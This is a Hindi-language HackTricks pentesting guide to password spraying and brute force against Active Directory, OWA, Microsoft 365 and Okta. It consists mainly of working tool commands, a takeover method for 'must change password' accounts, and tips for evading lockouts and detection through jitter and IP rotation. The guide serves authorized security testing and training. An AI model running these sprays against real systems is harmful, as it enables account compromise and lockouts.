# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>पासवर्ड स्प्रेइंग / ब्रूट फोर्स

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**पासवर्ड स्प्रेइंग**

एक बार जब आपको कई **मान्य यूज़रनेम** मिल जाएँ, तो आप खोजे गए प्रत्येक यूज़र के साथ सबसे **आम पासवर्ड** आज़मा सकते हैं (पर्यावरण की पासवर्ड नीति को ध्यान में रखें)।\
**डिफ़ॉल्ट** रूप से **पासवर्ड** की **न्यूनतम** **लंबाई** 7 होती है।

आम यूज़रनेम की सूचियाँ भी उपयोगी हो सकती हैं: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

ध्यान दें कि **कई गलत पासवर्ड आज़माने पर कुछ खाते लॉक हो सकते हैं** (डिफ़ॉल्ट रूप से 10 से अधिक प्रयासों पर)।

### <span class="translation-source-anchor" id="get-password-policy"></span>पासवर्ड नीति प्राप्त करें

यदि आपके पास किसी यूज़र के क्रेडेंशियल हैं या आप डोमेन यूज़र के रूप में शेल प्राप्त कर चुके हैं, तो आप **पासवर्ड नीति प्राप्त कर सकते हैं**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="linux-या-सभी-से-exploitation"></span><span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Linux (या सभी) से शोषण

- **crackmapexec का उपयोग करके:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- SMB/WinRM पर लक्षित, कम-शोर वाली स्प्रेइंग के लिए **NetExec (CME successor)** का उपयोग:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- [**kerbrute**](https://github.com/ropnop/kerbrute) (Go) का उपयोग करके

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(लॉकआउट से बचने के लिए आप प्रयासों की संख्या निर्दिष्ट कर सकते हैं):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (Python) - अनुशंसित नहीं है, कभी-कभी काम नहीं करता<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- **Metasploit** के `scanner/smb/smb_login` मॉड्यूल के साथ:

![पासवर्ड स्प्रेइंग - ब्रूट-फोर्स: Metasploit के scanner/smb/smb login मॉड्यूल के साथ](<../../images/image (745).png>)

- **rpcclient** का उपयोग करके:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Windows से

- [Rubeus](https://github.com/Zer1t0/Rubeus) के ऐसे version के साथ जिसमें brute module हो:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) के साथ (यह डिफ़ॉल्ट रूप से domain से users जनरेट कर सकता है और domain से password policy प्राप्त करके उसके अनुसार प्रयासों की संख्या सीमित करेगा):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1) के साथ

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="password-must-change-at-next-logon-accounts-को-identify-और-take-over-करें-samr"></span><span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>"अगले लॉगऑन पर पासवर्ड बदलना आवश्यक है" वाले खातों की पहचान करें और उन पर कब्ज़ा करें (SAMR)

कम शोर वाली एक तकनीक में एक निरापद/खाली पासवर्ड स्प्रे किया जाता है और उन खातों की पहचान की जाती है जो STATUS_PASSWORD_MUST_CHANGE लौटाते हैं। इससे पता चलता है कि पासवर्ड को ज़बरन समाप्त कर दिया गया था और पुराने पासवर्ड को जाने बिना उसे बदला जा सकता है।<sup>[[9]](#references)[[10]](#references)</sup>

कार्यप्रवाह:
- लक्ष्य सूची बनाने के लिए उपयोगकर्ताओं की गणना करें (SAMR के ज़रिए RID ब्रूट-फोर्स):

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- खाली पासवर्ड से स्प्रे करें और उन खातों को कैप्चर करने के लिए सफल हिट मिलने पर जारी रखें जिन्हें अगले लॉगऑन पर पासवर्ड बदलना आवश्यक है:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- प्रत्येक सफल हिट के लिए, NetExec के मॉड्यूल से SAMR के ज़रिए पासवर्ड बदलें ("must change" सेट होने पर पुराने पासवर्ड की ज़रूरत नहीं):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

परिचालन संबंधी नोट:
- Kerberos-आधारित कार्रवाइयों से पहले सुनिश्चित करें कि आपके होस्ट की घड़ी DC के साथ सिंक में हो: `sudo ntpdate <dc_fqdn>`.
- कुछ मॉड्यूल (जैसे RDP/WinRM) में (Pwn3d!) के बिना [+] का अर्थ है कि क्रेडेंशियल मान्य हैं, लेकिन खाते में इंटरैक्टिव लॉगऑन के अधिकार नहीं हैं।

## <span class="translation-source-anchor" id="brute-force"></span>ब्रूट फ़ोर्स

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>LDAP लक्ष्यीकरण और PSO-जागरूक थ्रॉटलिंग के साथ Kerberos प्री-ऑथ स्प्रेइंग (SpearSpray)

Kerberos प्री-ऑथ-आधारित स्प्रेइंग, SMB/NTLM/LDAP बाइंड प्रयासों की तुलना में कम शोर पैदा करती है और AD लॉकआउट नीतियों के साथ बेहतर तालमेल रखती है। SpearSpray, LDAP-आधारित लक्ष्यीकरण, एक पैटर्न इंजन और नीति-जागरूकता (डोमेन नीति + PSO + badPwdCount बफ़र) को जोड़कर सटीक और सुरक्षित रूप से स्प्रे करता है। यह BloodHound पाथिंग के लिए Neo4j में कॉम्प्रोमाइज़ किए गए प्रिंसिपल को टैग भी कर सकता है।<sup>[[1]](#references)</sup>

मुख्य विचार:
- पेजिंग और LDAPS समर्थन के साथ LDAP उपयोगकर्ता खोज; वैकल्पिक रूप से कस्टम LDAP फ़िल्टर का उपयोग।
- उपयोगकर्ताओं को लॉक होने से बचाने के लिए कॉन्फ़िगर करने योग्य प्रयास-बफ़र (थ्रेशोल्ड) छोड़ने हेतु डोमेन लॉकआउट नीति + PSO-जागरूक फ़िल्टरिंग।
- फ़ास्ट gssapi बाइंडिंग का उपयोग करके Kerberos प्री-ऑथ सत्यापन (DCs पर 4625 के बजाय 4768/4771 जनरेट करता है)।
- प्रत्येक उपयोगकर्ता के लिए, उसके pwdLastSet से प्राप्त नामों और समय-संबंधी मानों जैसे वेरिएबल का उपयोग करके पैटर्न-आधारित पासवर्ड जनरेट करना।
- थ्रेड, जिटर और प्रति सेकंड अधिकतम अनुरोधों के साथ थ्रूपुट नियंत्रण।
- BloodHound के लिए स्वामित्व वाले उपयोगकर्ताओं को चिह्नित करने हेतु वैकल्पिक Neo4j इंटीग्रेशन।

बुनियादी उपयोग और खोज:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

लक्ष्य निर्धारण और पैटर्न नियंत्रण:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

चुपके और सुरक्षा नियंत्रण:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Neo4j/BloodHound संवर्धन:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

पैटर्न सिस्टम का अवलोकन (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

उपलब्ध variables में शामिल हैं:
- {name}, {samaccountname}
- प्रत्येक user के pwdLastSet (या whenCreated) से समय-संबंधी मान: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- composition helpers और org token: {separator}, {suffix}, {extra}

ऑपरेशनल नोट्स:

- सबसे authoritative badPwdCount और policy-संबंधी जानकारी पढ़ने के लिए, -dc के साथ PDC-emulator को query करना बेहतर है।
- badPwdCount के resets observation window के बाद किए गए अगले प्रयास पर trigger होते हैं; सुरक्षित रहने के लिए threshold और timing का ध्यान रखें।
- Kerberos pre-auth attempts, DC telemetry में 4768/4771 के रूप में दिखाई देते हैं; सामान्य गतिविधि में घुल-मिल जाने के लिए jitter और rate-limiting का उपयोग करें।

> सुझाव: SpearSpray का default LDAP page size 200 है; आवश्यकतानुसार -lps से इसे समायोजित करें।

## Outlook Web Access

**Outlook पर password spraying** के लिए कई tools उपलब्ध हैं।

- [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/) के साथ
- [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/) के साथ
- [Ruler](https://github.com/sensepost/ruler) के साथ (विश्वसनीय!)<sup>[[5]](#references)</sup>
- [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) के साथ (Powershell)
- [MailSniper](https://github.com/dafthack/MailSniper) के साथ (Powershell)

इनमें से किसी भी tool का उपयोग करने के लिए, आपको users की एक सूची और spray करने के लिए एक password / passwords की एक छोटी सूची चाहिए।

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

क्लाउड स्प्रेइंग के लिए, पहले पता लगाएँ कि टेनेंट **managed**, **federated**, या **hybrid** है, क्योंकि endpoint और lockout का व्यवहार on-prem AD से अलग हो सकता है। Microsoft Entra में, **Smart Lockout** बदलता है कि बार-बार लगाए गए अनुमान lockout बजट का उपयोग कैसे करते हैं:<sup>[[7]](#references)</sup>

- **एक ही गलत पासवर्ड** को बार-बार आज़माने से lockout काउंटर लगातार नहीं बढ़ता, लेकिन **नए उम्मीदवार पासवर्ड** आज़माने से बढ़ता है।
- **परिचित** और **अपरिचित** स्थानों के काउंटर **अलग-अलग** होते हैं।
- **pass-through authentication (PTA)** का उपयोग करने वाले टेनेंट को गलत-पासवर्ड hash tracking का लाभ नहीं मिलता, इसलिए उन्हें क्लासिक lockout-संवेदनशील लक्ष्यों की तरह मानें।

व्यवहार में, हर राउंड में **एक पासवर्ड** स्प्रे करें, राउंड के बीच पर्याप्त अंतराल रखें, और ऐसे टूलिंग को प्राथमिकता दें जो अनुमान भेजने से पहले टेनेंट का वास्तविक auth flow पता लगा सके।

- [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray) के साथ, आप टेनेंट की जाँच-पड़ताल कर सकते हैं, `token_endpoint` का पता लगा सकते हैं, `msol`/`adfs`/`owa`/`okta` पर स्प्रे कर सकते हैं, और कई egress IPs के ज़रिए ट्रैफ़िक को घुमा सकते हैं:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- [**Spray365**](https://github.com/MarkoH17/Spray365) के साथ, आप फिर से शुरू की जा सकने वाली **निष्पादन योजना** पहले से बना सकते हैं, प्रमाणीकरण का क्रम यादृच्छिक कर सकते हैं, और लॉकआउट विंडो से बाहर रहने के लिए **प्रति उपयोगकर्ता न्यूनतम विलंब** लागू कर सकते हैं:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- [**o365spray**](https://github.com/0xZDH/o365spray) के साथ, आप tenant को validate कर सकते हैं, `onedrive` जैसे modules का उपयोग करके users की enumeration कर सकते हैं, और lockout window के दौरान **प्रति user एक प्रयास** रखते हुए `oauth2` या `adfs` के ज़रिए spray कर सकते हैं। यदि आपके पास पहले से FireProx API है, तो source IPs को वितरित करने के लिए उसे `--proxy-url` के साथ पास करें:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

हाल ही में ऑपरेटरों की कार्य-पद्धति का रुझान **वितरित क्लाउड स्प्रेइंग** की ओर भी बढ़ा है। [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) समय-सीमाओं, पासवर्ड शफलिंग, ADFS/M365 स्प्रेइंग और प्रमाणीकरण के बाद स्वचालित डेटा-बहिर्गमन का समर्थन करता है। हालिया वास्तविक दुरुपयोग में स्प्रे की लहरों को कई स्रोत भौगोलिक क्षेत्रों में फैलाने के लिए **Microsoft Teams API** के ज़रिए खाता गणना और **AWS क्षेत्र रोटेशन** का भी उपयोग किया गया।<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [SpearSpray – उपयोगकर्ता जानकारी से अपने Active Directory पासवर्ड स्प्रेइंग को बेहतर बनाएँ](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Impacket के साथ Kerberos ब्रूट-फ़ोर्सिंग (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Active Directory क्रेडेंशियल के लिए पासवर्ड स्प्रेइंग टूल](https://github.com/Greenwolf/Spray)
- [4] [Active Directory पासवर्ड स्प्रेइंग](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Outlook Web Access पर पासवर्ड स्प्रेइंग: रिमोट शेल](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [पासवर्ड स्प्रेइंग और RPCCLIENT के साथ अन्य मज़ेदार प्रयोग](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entra स्मार्ट लॉकआउट](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: हमलावरों ने TeamFiltration को सक्रिय किया: खाता अधिग्रहण अभियान](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: स्प्रे से gMSA और फिर DA/SYSTEM तक](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — Anonymous LDAP → पासवर्ड स्प्रे → SeBackupPrivilege → Domain Admin](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
